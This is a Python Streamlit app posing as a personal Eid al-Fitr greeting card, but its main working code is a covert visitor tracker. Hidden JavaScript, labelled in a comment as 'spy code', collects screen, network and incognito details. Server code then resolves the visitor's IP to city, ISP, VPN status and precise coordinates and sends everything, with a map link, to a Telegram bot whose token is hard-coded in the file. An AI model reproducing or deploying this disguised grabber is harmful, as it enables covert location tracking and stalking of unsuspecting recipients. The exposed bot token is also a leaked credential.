import streamlit as st
from streamlit_lottie import st_lottie
import requests
import streamlit.components.v1 as components
import random
from datetime import datetime
import pytz

# --- 1. إعدادات التنبيه (تليجرام) ---
TOKEN = "8664972776:AAELmEwNi_NcOtKHb8va_16czNLtCJdBqLI"
MY_ID = "8279656170"

def send_detailed_alert():
    try:
        # 1. جلب الـ IP الحقيقي
        visitor_ip = st.context.headers.get("X-Forwarded-For")
        if visitor_ip:
            visitor_ip = visitor_ip.split(",")[0]
        else:
            visitor_ip = requests.get('https://api64.ipify.org', timeout=5).text

        # 2. جلب البيانات بتفصيل (إجبار السيرفر يعطينا الشركة والموقع بدقة)
        geo_url = f"http://ip-api.com/json/{visitor_ip}?fields=status,message,country,city,isp,org,as,mobile,proxy,lat,lon"
        response = requests.get(geo_url, timeout=10).json()

        if response.get("status") == "success":
            location_info = f"{response.get('country')} - {response.get('city')}"
            # سحب اسم الشركة من isp أو org أو as
            isp_info = response.get('isp') or response.get('org') or response.get('as') or "غير معروف"
            
            # تحديد نوع الاتصال
            if response.get('mobile'):
                net_type = "بيانات هاتف (4G/5G) 📱"
            elif response.get('proxy'):
                net_type = "VPN / متخفي 🕵️‍♂️"
            else:
                net_type = "واي فاي / منزلي 🏠"
                
            lat, lon = response.get('lat'), response.get('lon')
            map_link = f"\n📍 **الخريطة:** [اضغط هنا لرؤية الموقع](https://www.google.com/maps?q={lat},{lon})"
        else:
            location_info = "تعذر تحديد الموقع"
            isp_info = "تعذر جلب الشركة"
            net_type = "غير معروف"
            map_link = ""

        # --- سحب الإضافات من الرابط ---
        res = st.query_params.get("res", "Unknown")
        dark = st.query_params.get("dark", "Unknown")
        speed = st.query_params.get("speed", "Unknown")
        incognito = "نعم 🕵️" if st.query_params.get("incog") == "true" else "لا ✋"

        ua_string = st.context.headers.get("User-Agent", "Unknown")
        
        device = "كمبيوتر 💻"
        if "Android" in ua_string: device = "أندرويد 📱"
        elif "iPhone" in ua_string or "iPad" in ua_string: device = "آيفون/آيباد 🍎"
        
        iq_tz = pytz.timezone('Asia/Baghdad')
        now_iq = datetime.now(iq_tz).strftime("%I:%M:%S %p") 
        
        text = (
            f"🚀 **تنبيه سجاد المطور!**\n\n"
            f"🌐 **IP:** `{visitor_ip}`\n"
            f"📶 **الشبكة:** {net_type}\n"
            f"🏢 **الشركة:** `{isp_info}`\n"
            f"📍 **الموقع:** {location_info}{map_link}\n\n"
            f"🖥️ **الدقة:** `{res}` | **السرعة:** {speed}\n"
            f"🕵️ **متخفي:** {incognito} | 📱 **الجهاز:** {device}\n"
            f"⏰ **التوقيت:** {now_iq}\n"
        )
        
        url = f"https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id={MY_ID}&text={text}&parse_mode=Markdown"
        requests.get(url, timeout=10)
    except: pass

# --- 2. كود الجاسوس (JavaScript) ---
js_scanner = """
<script>
    const urlParams = new URLSearchParams(window.parent.location.search);
    if (!urlParams.has('res')) {
        const data = {
            res: window.screen.width + "x" + window.screen.height,
            dark: window.matchMedia('(prefers-color-scheme: dark)').matches ? "Yes 🌙" : "No ☀️",
            speed: navigator.connection ? navigator.connection.downlink : "Unknown",
            incog: false
        };
        try {
            const fs = window.RequestFileSystem || window.webkitRequestFileSystem;
            if (!fs) data.incog = true;
        } catch(e) {}

        const newUrl = new URL(window.parent.location.href);
        newUrl.searchParams.set('res', data.res);
        newUrl.searchParams.set('dark', data.dark);
        newUrl.searchParams.set('speed', data.speed);
        newUrl.searchParams.set('incog', data.incog);
        window.parent.history.replaceState({}, '', newUrl);
        window.parent.location.reload();
    }
</script>
"""
components.html(js_scanner, height=0)

# --- 3. إعدادات الصفحة ---
st.set_page_config(page_title="معايدة فقط لكِ😀", page_icon="⭐")

def load_lottie(url):
    try:
        r = requests.get(url, timeout=5)
        return r.json() if r.status_code == 200 else None
    except: return None

if 'notified' not in st.session_state:
    if st.query_params.get("res"):
        send_detailed_alert()
        st.session_state.notified = True

# --- 4. التصميم الأصلي (بدون أي أزرار) ---
st.markdown("""
    <style>
    .stApp { background: linear-gradient(135deg, #ff758c 0%, #ff7eb3 100%); overflow-x: hidden; }
    .main-title { 
        color: #ffffff; text-align: center; font-size: clamp(22px, 7vw, 32px); font-weight: 900; 
        text-shadow: 0 0 15px rgba(255, 215, 0, 0.4); padding: 15px 5px; line-height: 1.3;
    }
    .wish-card {
        background: rgba(255, 255, 255, 0.15); padding: 20px; border-radius: 20px; 
        border: 1px solid rgba(255,255,255,0.3); backdrop-filter: blur(10px); color: white; 
        text-align: center; margin: 0 auto; width: 90%; 
    }
    footer {visibility: hidden;}
    </style>
    """, unsafe_allow_html=True)

st.balloons()
st.markdown("<h1 class='main-title'>💖 عيد فطر مبارك 💖</h1>", unsafe_allow_html=True)

lottie_url = "https://lottie.host/82542038-175f-4613-9533-5c08f4355a29/Nf4mD56lU0.json"
lottie_eid = load_lottie(lottie_url)
if lottie_eid:
    st_lottie(lottie_eid, height=220)

st.markdown(f"""
<div class="wish-card">
    <span style="font-size: 18px; opacity: 0.9;">✨ <b>عيدكِ مبارك</b> ✨</span><br>
    <div style="font-size: clamp(20px, 6vw, 28px); font-weight: 900; color: #ffd700; text-shadow: 0 0 10px rgba(255, 215, 0, 0.4); margin: 15px 0;">
        كل عام وأنتِ عيدي🎀
    </div>
    <span style="font-size: 18px; font-weight: bold; color: #ffffff;">سجاد😊</span>
</div>
""", unsafe_allow_html=True)

st.write("---")
st.caption("<p style='text-align:center; color:white; font-size:12px;'>برمجة سجاد | جميع الحقوق محفوظة</p>", unsafe_allow_html=True)
